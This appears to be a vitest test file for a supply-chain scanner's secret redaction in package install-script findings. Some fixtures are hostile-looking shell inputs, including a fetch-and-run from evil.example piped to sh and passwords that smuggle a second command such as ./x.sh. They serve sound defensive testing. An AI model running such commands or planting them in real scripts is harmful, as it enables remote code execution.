import { readFileSync } from "node:fs";
import { describe, expect, it, vi } from "vitest";
import { buildHtml } from "../report-template/render.mjs";
import { assembleEngagementDocument } from "./audit-report.js";
import type { Finding, ReportMeta } from "./findings.js";
import { toSarif } from "./sarif.js";
import { checkInstallScripts } from "./scan/supply-chain.js";
import { redactSecrets, shellArguments } from "./secret-redact.js";

const work = vi.hoisted(() => ({ calls: 0, characters: 0 }));
vi.mock("./secret-redact.js", async (original) => {
  const real = await original<typeof import("./secret-redact.js")>();
  return { ...real, redactSecrets: (text: string): string => {
    work.calls++;
    work.characters += text.length;
    return real.redactSecrets(text);
  } };
});

// GitLab #3834: the install-script row's own reader ended a value inside a quoted text at a stop mark, where the shared
// redactor reads on, and printed the rest. The row hides there what the redactor hides, and nothing beyond it; shapes the
// redactor prints are remainders (GitLab#3895, GitLab#4073). Every planted value
// is made up and built from pieces, so this file holds no whole credential-shaped literal.
const A = ["Quartz", "lime7"].join("");
const Z = ["Harbor", "fog9"].join("");
const W = ["Cedar", "moon4"].join("");
const H = "[REDACTED]";

const row = (text: string): Finding => checkInstallScripts([{ label: "package.json", scripts: { postinstall: text } }])[0]!;
const printed = (text: string): string => row(text).evidence.replace(/^.*?postinstall: /, "");
const meta: ReportMeta = {
  client: "Acme", subtitle: "Row review", date: "2026-12-29", commit: "abc1234", auditor: "Harvey", confidential: false,
  overallHealth: 7, tenantIsolation: "Not assessed", authModel: "Fixture", headline: "h", scope: "s", methodology: "m", outOfScope: "o",
};
// The three places a row reaches a client: the finding, the rendered report and the SARIF export.
const hiddenEverywhere = (script: string, parts: readonly string[] = [A, Z]): void => {
  const finding = row(script);
  const document = assembleEngagementDocument([{ module: "M3", status: "ran", detail: "fixture" }], { connected: false, dynamic: false, llm: false }, [finding], meta);
  const places = { finding: JSON.stringify(finding), html: buildHtml(document), sarif: JSON.stringify(toSarif([finding], { coverage: [{ module: "M3", status: "ran" }] } as never)) };
  for (const [place, text] of Object.entries(places)) {
    expect.soft(text, `${place}: ${script}`).toContain("postinstall");
    for (const part of parts) expect.soft(text, `${place}: ${script}`).not.toContain(part);
  }
};

describe("a quoted value in an install-script row is hidden to its end (GitLab #3834)", () => {
  it.each(["&", ";", "|", "(", ")", "[", "]", "{", "<", ">"])("a connection string whose password holds %j", (mark) => {
    for (const q of ['"', "'"]) hiddenEverywhere(`psql ${q}postgres://bob:${A}${mark}${Z}@h.invalid/db${q} go`);
    hiddenEverywhere(`DATABASE_URL="postgres://bob:${A}${mark}${Z}@h.invalid/db" node a.js`);
    hiddenEverywhere(`sh -c "psql 'postgres://bob:${A}${mark}${Z}@h.invalid/db' -c x; next"`);
    if (mark !== "{") expect(printed(`psql "postgres://bob:${A}${mark}${Z}@h.invalid/db" go`)).toBe(`psql "postgres://${H}@h.invalid/db" go`);
  });

  it.each([";", "|", "(", ")", "[", "]", "#", "?", "'"])("a clone address whose password holds %j", (mark) => {
    hiddenEverywhere(`git clone "https://bob:${A}${mark}${Z}@h.invalid/r.git" go`);
    if (!/[';|()#?]/.test(mark)) hiddenEverywhere(`git clone https://bob:${A}${mark}${Z}@h.invalid/r.git go`); // outside quotes the shell acts on those
    hiddenEverywhere(`git clone https://bob:"${A}${mark}${Z}"@h.invalid/r.git go`);
    hiddenEverywhere(`psql "postgres://bob:${A}${mark}${Z}@h.invalid/db" go`);
  });

  it("an address in quotes whose password holds several marks", () => {
    hiddenEverywhere(`tool "postgres://bob:${A};b|${Z}@h.invalid/db" go`);
    hiddenEverywhere(`sh -c "tool 'postgres://bob:${A};b|${Z}@h.invalid/db'; next"`);
  });

  it.each([";", "|", "(", "<", ">", "&&"])("a query value that holds %j", (mark) => {
    hiddenEverywhere(`curl "https://h.invalid/x?token=${A}${mark}${Z}" go`);
    hiddenEverywhere(`curl "https://h.invalid/x?v=1&token=\${TOKEN}${mark}${Z}" go`, [Z]);
    expect(printed(`curl "https://h.invalid/x?v=1&token=${A}${mark}${Z}" go`)).toBe(`curl "https://h.invalid/x?v=1&token=${H}" go`);
  });

  it("a dotted value that starts an assignment, and an argument in quotes with its key that holds a pipe", () => {
    for (const stop of [">", "&", ")"]) hiddenEverywhere(`CMD="db.passwd=${A}${stop}${Z}" go`);
    for (const key of ["--password=", "--pwd=", "--token="]) hiddenEverywhere(`tool "${key}${A}|${Z}" go`);
  });

  // Every command form by every mark: where the shared redactor hides a planted part inside a quoted text, the row does too.
  // One script holds several values, in each order, because a piece of text is placed by what stands around it.
  it("prints no part the shared redactor hides, over command forms by marks", () => {
    const keys: [string, string][] = [["mysql -p", ""], ["tool pwd=", ""], ["tool --pwd=", ""], ["MYSQL_PWD=", ""], ["tool --password ", ""], ["tool password: ", ""], ["tool --token ", ""], ["db.passwd=", ""], ["git clone https://bob:", "@h.invalid/r.git"], ["psql postgres://bob:", "@h.invalid/db"], ["curl https://h.invalid/x?token=", ""], ["curl https://h.invalid/x?v=1&token=", "&ref=main"]];
    const marks = ["&", ";", "|", "<", ">", "(", ")", "[", "]", "{", "}", "/", "#", "?", ",", ":", "=", "@", "!", "~", "^", "&&", "\\\n", "\\\n  ", "\n", "; "];
    const forms: ((key: string, value: string, tail: string, other: string) => string)[] = [
      (key, value, tail) => `${key.slice(0, key.lastIndexOf(" ") + 1)}"${key.slice(key.lastIndexOf(" ") + 1)}${value}${tail}" go`,
      (key, value, tail) => `sh -c '${key}${value}${tail} db' && done`,
      (key, value, tail, other) => `sh -c "${key}${value}${tail}; ${other}" go`,
      (key, value, tail, other) => `sh -c "${other}; ${key}${value}${tail}" go`,
      (key, value, tail, other) => `sh -c "${key}'${value}'${tail}; ${other}; ${key}'${value}'${tail}" go`,
      (key, value, tail) => `a "${key}${value}${tail}" && b '${key}${value}${tail}' && c "${key}${value}${tail}"`,
    ];
    const leaks: string[] = [];
    let judged = 0;
    for (const form of forms) for (const [key, tail] of keys) for (const mark of marks) for (const value of [`${A}${mark}${Z}`, `${mark}${A}${Z}`]) {
      const script = form(key, value, tail, `tool --token ${W}`);
      const [shared, own] = [redactSecrets(script), printed(script)];
      for (const part of [A, Z, W]) {
        if (!script.includes(part) || shared.includes(part)) continue;
        judged++;
        if (own.includes(part)) leaks.push(script);
      }
    }
    expect(leaks).toEqual([]);
    expect(judged).toBeGreaterThan(4_000);
  });

  it("hides repeated values, and prints as before where which text is hidden is not certain", () => {
    for (const times of [3, 300]) {
      const script = `${"tool --token abcdefgh1; ".repeat(times)}sh -c "${`psql 'postgres://bob:${A};${Z}@h.invalid/db'; `.repeat(3)}"`;
      hiddenEverywhere(script);
    }
    // More pieces than are placed: the redactor hides these, and the row does not say which text it is.
    const many = `a ${`"https://h.invalid/x?token=${A};${Z}" `.repeat(300)}`;
    expect(redactSecrets(many).split(H).length).toBeGreaterThan(257);
    expect(printed(many)).toContain(`;${Z}"`);
  });

  it("reads a script at most a fixed number of times, whatever it holds", () => {
    for (const piece of ['sh -c "tool --token abcdefgh1;x" ', '"https://h.invalid/x?token=a;b" ', "'postgres://a:b;c@h.invalid/d' ", "mysql -p 'a\n b' ", 'tool --token "abcdefgh1"; ']) {
      const cost = (length: number): { calls: number; characters: number } => {
        Object.assign(work, { calls: 0, characters: 0 });
        printed(piece.repeat(Math.floor(length / piece.length)));
        return { ...work };
      };
      const [half, full] = [cost(1_800), cost(3_600)]; // a longer row than the print limit gets no added hiding
      expect.soft(full.characters / half.characters, piece).toBeLessThan(2.3);
      expect.soft(full.calls / half.calls, piece).toBeLessThan(2.3);
    }
  });

  // A key call left open is read on into later quoted texts, so a statement read alone can be hidden further than the same
  // statement in its script. The expected rows are the ones printed without the added hiding.
  it.each(["crypt(a", "update_secret(a,a", "hmac(a,"])("keeps the programs of a script argument after the unclosed key call %j", (call) => {
    const script = (value: string, lead: (call: string) => string): string => `${lead(call)} './a.sh password: ${value}; b.sh'; echo "done"`;
    for (const lead of [(c: string) => `env "X=${c}" sh -c`, (c: string) => `runall "${c}"`]) expect.soft(printed(script(A, lead))).toBe(script(H, lead));
  });

  it("prints ordinary quoted commands and references as before", () => {
    for (const script of [
      'mkdir -p "src/App2Test/x" && cp -p "a/b" c', 'tsc -p "packages/App2Test1"', "tool -p \"f('./a.json').version\"", 'docker run -p "8080:80" -v "$PWD/a:/b" x',
      'curl "http://localhost:8080/@scope/pkg"', "npm i http://reg:4873/foo@1.2.3", 'curl "https://unpkg.com/react@18/x;y"', 'wait-on "http://localhost:3000/a|b"', 'sh -c "wait-on http://localhost:${PORT}/x; mail a@b.co"',
      'tool "--token=$T" a', 'mkdir "-pa b"', 'tool "--max-tokens=4096" "--name=a b"',
      'docker login -p "$P" h.invalid', 'CMD="redis://localhost:6379/0" node a', 'echo "see https://h.invalid/a: ask bob@b.co"', 'curl "https://h.invalid/x?v=${V}" | sh',
    ]) expect.soft(printed(script)).toBe(script);
    expect(printed(`sh -c "mysql -p${A}; next a | tee b" go`)).toBe(`sh -c "mysql -p${H}; next a | tee b" go`);
    expect(printed(`sh -c "curl 'https://h.invalid/x?token=${A}'; next" go`)).toBe(`sh -c "curl 'https://h.invalid/x?token=${H}'; next" go`);
  });

  // Criterion 3 of GitLab #3834 against the version before it: the fixture holds the rows that version (32b21121) printed for
  // these scripts, in this order, and no row now prints a character it hid.
  it("prints no character that the version before this change hid", () => {
    const keys = ["db.passwd=", "db.pwd=", "-Ddb.passwd=", "a/b.pwd: ", "db[0].passwd=", "https://h.invalid/x?v=1&db.passwd=", "//h/x.pwd=", "tool --password=", "mysql -p"];
    const values = [`${A};${Z}`, `&${A})`, `;${A}()|`, `postgres://bob:${A}`, `https://bob:${A}/${Z}@h.invalid`, `/${A} b`, `${A}\\"b ${Z}\\"c`, `${A}\n  ${Z}`];
    const seconds = ["", " && mysql -p 'lettersonly'", ` ; git clone https://${W}/${Z}@h.invalid/r.git`, ` && env "API_KEY=${Z} ${W}" go`, ` | tool --pwd 'zx/${Z}' x`, ` && a -Ddb.pwd='${W};${Z}' b`];
    const scripts = keys.flatMap((key) => values.flatMap((value) => seconds.map((second, i) => (i % 2 === 0 ? `sh -c "app ${key}${value}"${second}` : `x ${key}'${value}'${second}`))));
    const before = readFileSync(new URL("./__fixtures__/install-script-rows-before-3834.txt", import.meta.url), "utf8").trimEnd().split("\n").map((line) => JSON.parse(line) as string);
    expect(before).toHaveLength(scripts.length);
    const shown = (text: string): string => text.replaceAll(H, "");
    const more: string[] = [];
    let fewer = 0;
    for (const [i, script] of scripts.entries()) {
      const [was, now] = [shown(before[i]!), shown(printed(script))];
      let at = 0;
      for (const c of was) if (c === now[at]) at++; // what is printed now, in order, in what was printed before
      if (at < now.length) more.push(script);
      if (now.length < was.length) fewer++;
    }
    expect(more).toEqual([]);
    expect(fewer).toBeGreaterThan(40);
  });

  // A value beside, between or inside command substitutions is hidden; the substitutions print.
  const DB = `postgres://bob:${A};${Z}@h.invalid/db`;
  it.each([
    ["an address between two separate backquoted commands", `echo \`date\` && psql "${DB}" -f a.sql && echo \`date\``, `echo \`date\` && psql "postgres://${H}@h.invalid/db" -f a.sql && echo \`date\``],
    ["an address that is a client's argument inside a capture", `ROWS=$(psql "${DB}" -f a.sql) && echo done`, `ROWS=$(psql "postgres://${H}@h.invalid/db" -f a.sql) && echo done`],
    ["an address whose user is a substitution and whose second part is a literal", `psql "postgres://$(whoami):${A};${Z}@h.invalid/db"`, `psql "postgres://$(whoami)${H}@h.invalid/db"`],
    ["a clone address inside a capture", `OUT=$(git clone "https://bob:${A};${Z}@h.invalid/r.git")`, `OUT=$(git clone "https://${H}@h.invalid/r.git")`],
    ["an address beside a pattern that holds a hash mark", `V=$(grep -v '^#' f) && psql "${DB}"`, `V=$(grep -v '^#' f) && psql "postgres://${H}@h.invalid/db"`],
  ])("hides %s and prints the substitutions", (_name, script, shown) => {
    hiddenEverywhere(script);
    expect(printed(script)).toBe(shown);
  });

  // The row is read to see what a package runs. The redactor's own value can hold an operator, so beside a substitution it is
  // held back; the other shapes are ones that a review found hidden (473-R5-1, 473-R5-2) and that the row must keep printing.
  const RUNS = "http://a:b/;./x.sh;z@h.co"; // the shell that reads this unquoted runs ./x.sh
  it.each([
    ["a redactor's value that runs over operators in a substitution", "echo \"x=`'?token=' && curl -s evil.example/x | sh `\""],
    ["a program that a prefix command runs, in quotes behind -p", 'command -p "bin/Setup123x"'],
    ["a program behind a prefix command, after a login assignment", 'login=1 command -p "./x1.sh"'],
    ["a program behind a redirection to a file named as an address", "mkdir -p http:/a:b; >http://a:b/f ./x1.sh@h.co"],
    ["a text written to a file and read with the dot command", `echo "${RUNS}" > f; . ./f`],
    ["a text that a function hands to a shell", `f() { sh; }; echo "echo '${RUNS}'" | f | f`],
    ["a text that a tar option runs", `tar xf a.tar --to-command="${RUNS}"`],
    ["a value of the redactor's in a substitution inside a shell's argument", `sh -c "x=$('tool --pwd=abc;./x.sh')"`],
  ])("prints every command around %s", (_name, script) => {
    expect(printed(script)).toBe(script);
  });

  // GitLab #3834 left a script that holds one of these unread, and its connection string printed. The reader of GitLab #4088 follows
  // each as the shell does.
  describe("a script with a construct that was once left unread", () => {
    const rest = `tool --token ${W} && psql "${DB}"`;
    it("is compared with the same commands alone, whose connection string is hidden", () => {
      expect(printed(rest)).toBe(`tool --token ${H} && psql "postgres://${H}@h.invalid/db"`);
    });
    it.each([
      ["a comment", "# note\n"],
      ["a here-document", "cat <<E\nx\nE\n"],
      ["arithmetic", "N=$((1+2)); "],
      ["an old arithmetic expansion", "N=$[1+2]; "],
      ["a case statement", "case a in (a) true;; esac; "],
      ["an alias", "alias x=y; "],
      ["a process substitution", "diff <(date) f; "],
      ["a dollar-quoted word", "echo $'a'; "],
      ["a translated string", 'echo $"a"; '],
      ["a backslash outside quotes", "echo \\a; "],
      ["a backslash in single quotes", "tr -d '\\n' < f; "],
      ["a backquote in single quotes", "echo '`'; "],
      ["a substitution opener in single quotes", "echo '$('; "],
      ["a double quote mark in single quotes", "echo '\"'; "],
      ["an apostrophe in double quotes", 'echo "it\'s"; '],
      ["an escaped quote mark without its pair", 'echo "\\""; '],
      ["an escaped substitution opener", 'echo "\\$(date)"; '],
      ["a backquote in double quotes", 'echo "`date`"; '],
      ["quote marks in backquotes", 'echo `echo "a"`; '],
      ["an escaped quote mark in a substitution", 'echo "$(echo "\\"a\\"")"; '],
      ["an expansion with a default", "echo ${X:-y}; "],
      ["a process number", "echo $$; "],
      ["an opening split over two lines", "echo $\\\n(date); "],
      ["a closing bracket with no opening", "echo a); "],
    ])("hides the connection string behind %s, and prints the commands", (_name, construct) => {
      hiddenEverywhere(`${construct}${rest}`, [A, Z, W]);
      expect(printed(`${construct}${rest}`)).toBe(`${construct}tool --token ${H} && psql "postgres://${H}@h.invalid/db"`);
    });
    it.each([["an opening bracket", " (true"], ["a quote mark", ' "a'], ["an apostrophe", " 'a"]])("hides it in front of %s that nothing closes", (_name, end) => {
      expect(printed(`${rest};${end}`)).toBe(`tool --token ${H} && psql "postgres://${H}@h.invalid/db";${end}`);
    });
  });

  // curl's user flag with a name and nothing after the colon gets a marker that hides no character. A value hidden in the same
  // quoted command once turned that whole command into one marker.
  it("prints the commands beside an empty value and a connection string with a semicolon", () => {
    const script = (last: string): string => `bash -c "npm run build && curl -u ci: h.example/up && ${last}"`;
    const command = script(`psql 'postgres://bob:${A};${Z}@h.invalid/db' -f a.sql`);
    hiddenEverywhere(command);
    expect(printed(command)).toBe(`bash -c "npm run build && curl -u ci:${H} h.example/up && psql 'postgres://${H}@h.invalid/db' -f a.sql"`);
  });

  // Where the print limit cuts a row is decided before values are hidden in it, so a shorter row reaches no further into the script
  // (review findings 473-S5-1 and 473-R5-3), and the values in front of the limit are hidden all the same (GitLab #4088).
  const EARLY = `psql "${DB}" && `;
  const late = `git clone https://bob:${W};x@h.invalid/r.git`; // prints as before wherever the row reaches it
  it("a long script's row reaches no further than the one printed before", () => {
    const long = `${"psql 'postgres://bob:" + "q".repeat(300) + ";r@h.invalid/db' && "}${EARLY}${"echo abc && ".repeat(303)}${late}`;
    expect(long.length).toBeGreaterThan(4_000);
    hiddenEverywhere(long, [W]);
    expect(printed(long)).not.toMatch(new RegExp(`${A}|${Z}`));
  });

  it("a row that hiding makes longer than the print limit keeps its last command", () => {
    const short = `psql "postgres://u:a;b@h.invalid/d" && `.repeat(20);
    const script = `${short}echo ${"z".repeat(3_990 - short.length)} end`;
    expect(script.length).toBeLessThan(4_000);
    expect(printed(script)).toMatch(/ end$/);
    expect(printed(script)).not.toContain("u:a;b");
  });

  it.each([
    ["a comment behind the length limit", `${EARLY}echo ${"w".repeat(17_000)} # note`],
    ["a here-document behind the length limit", `${EARLY}echo ${"w".repeat(17_000)}; cat <<E\nx\nE`],
    ["a block of withheld lines", `echo '${["-----BEGIN PRIVATE", " KEY-----\nabcd\n-----END PRIVATE", " KEY-----"].join("")}'; ${EARLY}true`],
  ])("hides the connection string in a script with %s", (_name, script) => {
    hiddenEverywhere(script);
    expect(printed(script)).toContain(`psql "postgres://${H}@h.invalid/db" && `);
  });

  // GitLab #4073: a slash made a password look like a path, and a line break ended a quoted value early. The value is hidden where
  // the command is known to take it as data; the shared redactor hides the same.
  describe("a password with a slash, and a value over a line break (GitLab #4073)", () => {
    const QUOTES: ((value: string) => string)[] = [(v) => `"${v}"`, (v) => `'${v}'`];
    const inShell = (script: (q: string) => string): string[] => [script('"'), script("'"), `sh -c "${script("'")}; next"`, `sh -c '${script('"')}; next'`, `sh -c "${script('\\"')}; next"`, `OUT=$(${script('"')}) && next`];
    const everywhere = (scripts: readonly string[], parts?: readonly string[]): void => {
      for (const script of scripts) {
        hiddenEverywhere(script, parts);
        for (const part of parts ?? [A, Z]) expect.soft(redactSecrets(script), script).not.toContain(part);
      }
    };

    it.each(["mysql -p ", "mysql -u root -p ", "mysqldump -h db -p ", "docker login -u bob -p ", "docker exec -i db mysql -u root -p ", "DB=x sudo mysql -p ", "docker login -p"])("hides a slash value after %j", (key) => {
      everywhere(inShell((q) => `${key}${q}${A}/${Z}${q} app`));
      everywhere([`${key}${A}/${Z} app`, `${key}"/${A}" app`, `${key}"${A}/;${Z} x" app`]);
    });

    it.each(["/", "/;", "/a b|", " ", "/x?y#", "@x/", "\n"])("hides a quoted clone address whose password holds %j", (mark) => {
      for (const git of ["git clone ", "git -C d clone --depth 1 -b main ", "cd x && git clone -q --branch=main "]) everywhere(inShell((q) => `${git}${q}https://bob:${A}${mark}${Z}@h.invalid/r.git${q} $DIR`));
      everywhere([`git clone "https://bob:8443/${Z}@h.invalid/r.git"`, `git clone "https://b.lee:8443/${Z}@h.invalid/r.git"`, `git clone "https://bob:$P/${Z}@h.invalid/r.git"`], [Z]);
      expect(printed(`git clone "https://bob:${A}${mark}${Z}@h.invalid/r.git" d`)).toBe(`git clone "https://${H}${mark.includes("?") ? "" : "@h.invalid/r.git"}" d`);
    });

    it.each([["a plain line break", "\n"], ["a carriage return and line break", "\r\n"], ["a backslash break", "\\\n"], ["a backslash break and indentation", "\\\n  "], ["two breaks", "\nx\n\t"]])("hides a quoted value to its closing mark over %s", (_name, mark) => {
      for (const [first, last] of [[A, Z], ["ab", Z]] as const) {
        const value = `${first}${mark}${last}`;
        for (const key of ["mysql -p", "mysql -p ", "docker login -u bob -p ", "tool --pwd ", "tool --password=", "docker login --password "]) {
          everywhere(inShell((q) => `${key}${q}${value}${q} app`), [first === A ? A : `${first}\n`, last]);
        }
        for (const quote of QUOTES) everywhere([`mysql ${quote(`-p${value}`)} app`, `tool ${quote(`--pwd=${value}`)} app`], [last]);
      }
    });

    it("hides the same values, and nothing beside them, in a script the row's reader leaves unread", () => {
      for (const lead of ["# it's\n", "cat <<E\nx'\nE\n", "echo ${X:-y}; ", "N=$((1+2)); "]) {
        for (const [script, shown] of [[`mysql -p "${A}/${Z}" app`, `mysql -p "${H}" app`], [`git clone "https://bob:${A}/${Z}@h.invalid/r.git"`, `git clone "https://${H}@h.invalid/r.git"`], [`tool --pwd "ab\\\n  ${Z}" x; ./x.sh`, `tool --pwd "${H}" x; ./x.sh`]] as const) {
          expect.soft(printed(`${lead}${script} && ./y.sh`)).toBe(`${lead}${shown} && ./y.sh`);
        }
      }
    });

    // Each of these runs or names the program in it.
    it.each([
      ["a shell in a container named as the client", 'docker exec mysql sh -p "./bin/x.sh"'],
      ["a client the script defines itself", 'mysql() { sh -c "$2"; }; mysql -p "a/;./x.sh"'],
      ["a client the script defines as an alias", `alias ll='ls -l' mysql='sh -c'\nmysql -p "a/;./x.sh"`],
      ["the value of an ordinary long option", 'kubectl create cm s --from-literal "k=Setup123x\n./x.sh"'],
      ["a text that ends in a password flag, in a script in single quotes", `sh -c 'echo "(a) --secret-key "\n./x.sh\necho " b"'`],
      ["the same behind a capture of the container's name", 'V=$(docker exec mysql sh -p "./bin/x.sh")'],
      ["a value whose first line is in a comment", '# note; mysql -p "a\n./x.sh\nb"'],
      ["the same behind a value over two lines and an apostrophe", `tool 'x\ny'; # it's; mysql -p "a\n./x.sh\nb"`],
      ["a value whose mark a comment holds the pair of", '# a "b\nc "; tool "--pwd=a\n./x.sh\nb"'],
      ["marks that close the text around the client", 'sh -c "mysql -p "a\n./x.sh\nb" app"'],
      ["a client's name that echo prints", "echo mysql -p 'a/;./x.sh;b' | sh"],
      ["the same behind a substitution", "echo $(date) mysql -p 'a/;./x.sh;b' | sh"],
      ["ordinary paths", 'mkdir -p "src/a/b" && cp -p "a/b" c && command -p "bin/Setup123x" && tsc -p "packages/App2Test1"'],
      ["an address with a port, and references", 'git clone "https://h.invalid:8443/a@b/r.git" && git clone "https://h.invalid:$PORT/a@b" && docker login -p "$A/$B"'],
    ])("prints %s", (_name, script) => {
      expect(printed(script)).toBe(script);
      expect(redactSecrets(script)).toBe(script);
    });

    // The shell ends the password at the operator or the substitution and runs what follows. The row hides the one and prints the other
    // (GitLab #4088); the shared redactor prints both.
    it.each([
      ["escaped marks that open no text", `eval 'mysql -p \\"a/;./x.sh;b\\" app'`, `eval 'mysql -p ${H};./x.sh;b\\" app'`],
      ["the same behind a double-quoted text over two lines", `eval 'tool "x\ny"'; eval 'mysql -p \\"a\n./x.sh\nb\\" app'`, `eval 'tool "x\ny"'; eval 'mysql -p ${H}\n./x.sh\nb\\" app'`],
      ["escaped marks in a substitution", 'V="$(mysql -p \\"a/;./x.sh;b\\" app)"', `V="$(mysql -p ${H};./x.sh;b\\" app)"`],
      ["a substitution in a password", 'mysql -p "a/$(./x.sh)" app', `mysql -p "${H}$(./x.sh)" app`],
    ])("hides the password and prints the program behind %s", (_name, script, shown) => {
      expect(printed(script)).toBe(shown);
      expect(redactSecrets(script)).toBe(script);
    });

    // A JavaScript runner runs the value of `-p`, so only a known client's is read past its first line.
    it.each(["node", "ts-node", "bun", "tsx", "cd x && node", "node -r dotenv/config", "npx tool"])("prints the second line behind the bare short flag of %j", (command) => {
      for (const quote of ['"', "'"]) {
        const script = (first: string): string => `${command} -p ${quote}${first}\nrequire(./postinstall.js)${quote}`;
        expect.soft(printed(script("const A1=2;"))).toBe(script(H));
        expect.soft(redactSecrets(script("const A1=2;"))).toBe(script(H));
      }
    });

    it("ends a bare value at a written line break, behind which a program can follow", () => {
      for (const script of ['echo "mysqldump -p a/b\\n./x.sh" | sh', "printf 'docker login -p a/b\\n./x.sh' | sh"]) {
        expect.soft(printed(script)).toBe(script.replace("a/b", H));
        expect.soft(redactSecrets(script)).toBe(script.replace("a/b", H));
      }
    });

    // The shell pairs the apostrophe in the comment with the next one, so what stands between the client's marks is no one word.
    it("leaves a value read across the script's own quote marks as before", () => {
      const script = "# it's; mysql -p 'a/;./x.sh' app";
      expect(printed(script)).toBe(script);
    });

    it.each(['eval tool --pwd "ab\n./x.sh"', 'echo --pwd "ab\n./x.sh" | sh', 'echo $(date) --pwd "ab\n./x.sh" | sh', `tool "a\n b" c && echo "eval --pwd 'ab\n./x.sh'" | sh`, 'eval tool \\\n --pwd "ab\n./x.sh"'])("prints the second line of a text that is run: %j", (script) => {
      expect(printed(script)).toContain("./x.sh");
      expect(redactSecrets(script)).toContain("./x.sh");
    });

    // The value ends the text in a backslash, so its closing mark is never found: this once searched for it without end.
    it("reads a value with no closing mark that ends in a backslash", () => {
      expect(redactSecrets(`tool --pwd "ab\n${A}\\`)).toBe(`tool --pwd "${H}\n${A}\\`);
    });

    // Every character is searched a bounded number of times, whatever stands in the text: the work is counted, not timed.
    it.each(['tool --pwd "', "mysql -p 'a/", "git -c git clone ", 'mysql -u a -p \\"b/c ', "a ( ", "mysql ", '--pwd "a\n', "docker exec mysql -h a ", '--pwd "$(', "alias a=b mysql ", '# a " --pwd "b\n'])("reads %j repeated in linear work", (piece) => {
      const cost = (length: number): number => {
        const text = piece.repeat(Math.floor(length / piece.length));
        let characters = 0;
        const [search, exec] = [String.prototype.indexOf, RegExp.prototype.exec];
        const find = vi.spyOn(String.prototype, "indexOf").mockImplementation(function (this: string, needle: string, from = 0) {
          const at = search.call(this, needle, from);
          characters += (at < 0 ? this.length : at) - Math.min(from, this.length) + 1;
          return at;
        });
        const match = vi.spyOn(RegExp.prototype, "exec").mockImplementation(function (this: RegExp, input: string) {
          const from = this.global || this.sticky ? this.lastIndex : 0;
          const found = exec.call(this, input);
          characters += found === null ? (this.sticky ? 1 : input.length - from) : found.index + found[0].length - from;
          return found;
        });
        try {
          shellArguments(text);
        } finally {
          find.mockRestore();
          match.mockRestore();
        }
        return characters;
      };
      expect(cost(40_000) / cost(20_000)).toBeLessThan(2.3);
    });

    it("leaves a text with an open quote mark, and a value past the length read, as the other rules read it", () => {
      const log = `run --pwd "ab\nstep one done\nstep "two" done\n`;
      expect(redactSecrets(log)).toBe(`run --pwd "${H}\nstep one done\nstep "two" done\n`);
      expect(redactSecrets(`tool --pwd "ab\n${"x ".repeat(2_100)}${Z}" y`)).toContain(Z);
      expect(redactSecrets(`tool --pwd "ab\n${"x ".repeat(2_000)}${Z}" y`)).not.toContain(Z);
    });
  });

  // GitLab #3834 and #4088 ask for the shapes that still print. Each is printed on purpose, for the reason in its name.
  it.each([
    ["a slash password of a client the script defines itself as a shell, which runs it", `mysql() { sh -c "$2"; }; mysql -p "${A}/${Z}" app`],
    ["the second line of a text that is run, which is a command of its own", `eval tool --pwd "${A}\n${Z}"`],
    ["the same through echo and a pipe", `echo --pwd "${A}\n${Z}" | sh`],
    ["the same through ssh", `ssh h mysql -p "${A}\n${Z}"`],
    ["a value read as a variable, whose name is no secret", `mysql -p "$${A}"`],
    ["a slash after an unknown command's spaced short flag, in a plain word that reads as a path", 'tool -p "quartz/lime"'],
    ["an assignment in quotes handed to a command that is not known to take one, after a blank", `tool "API_KEY=${A} ${Z}" go`],
    ["a web address with a slash and an operator, handed to a command that is not known, which may run it", `tool "http://bob:${A}/;${Z}@h.invalid/r" go`],
    ["a value with an operator of a client behind a command that is not known, which may hand its words to a shell", `tmux new mysql -p "${A}/;${Z}" db`],
    ["what follows a line break in a bare address, which is a command", `git clone https://bob:${A}\n${Z}@h.invalid/r.git`],
    ["what follows an operator in an address straight in a shell's argument, which is a command", `sh -c "git clone https://bob:${A}/;${Z}@h.invalid/r.git"`],
    ["a connection string with a slash and an operator, handed to a command that is not known, which may run it", `tool "postgres://bob:${A}/;${Z}@h.invalid/d" go`],
    ["an argument in quotes with its key and a blank, handed to a command that is not listed", `tool "--password=${A} ${Z}" go`],
    ["the same inside a quoted command", `sh -c "tool '--password=${A} ${Z}'"`],
    ["the same assignment handed to a program or a container", `env "API_KEY=${A} ${Z}" go; docker run -e "DB_PASSWORD=${A} ${Z}" img`],
    ["a value with an escaped quoted part and text behind it, handed to a command that is not listed", `sh -c "tool password=${A}\\"b ${Z}\\"tail" go`],
    ["mysql's attached value in a quoted command that ends it at a blank", `sh -c "mysql -p${A}\\"b ${Z}\\"tail" go`],
    ["a query value with a blank, handed to a command that is not listed", `tool "https://h.invalid/x?token=${A} ${Z}" go`],
    ["a connection string in a shell's text that ends at a blank", `sh -c "psql postgres://bob:${A} ${Z}@localhost/db"`],
    ["a connection string with a slash behind a backquote that has no partner, which no shell reads", `echo \`; psql "postgres://bob:${A}/${Z}@h.invalid/d"`],
    ["a connection string with a line break in a variable, which a program can read and run", `DATABASE_URL="postgres://bob:${A}\n${Z}@h.invalid/d" node a.js`],
    ["the same behind an option", `tool --url="postgres://bob:${A}/;${Z}@h.invalid/d" go`],
    ["a value in quotes with its key and a blank and an operator, handed to a command that is not known", `tool "--password=${A} ;${Z}" go`],
    ["a value in quotes behind its key that starts with an operator, handed to a command that is not known", `tool pwd="; ${A}"`],
    ["a slash value in plain small letters behind a command that is not known and another word", `retry mongo h -p "quartz/lime"`],
    ["an address with an operator that the script keeps in a variable, uses again and may run", `U="postgres://bob:${A}/;${Z}@h.invalid/d"; sh -c "echo $U"`],
    ["a password that the script keeps in a variable, uses again and may run", `X_PWD=/${A}; $X_PWD`],
    ["a slash password of a client whose name the script gives to a program that is not known", `mysql() { x "$@"; }; mysql -p "${A}/${Z}"`],
    ...[";", "|", ")"].map((mark): [string, string] => [`what follows ${mark} in a clone address outside quotes, which is a command`, `git clone https://bob:${A}${mark}${Z}@h.invalid/r.git go`]),
  ])("still prints %s", (_name, script) => {
    expect(printed(script)).toMatch(new RegExp(`${A}|${Z}|quartz/lime`));
  });
});
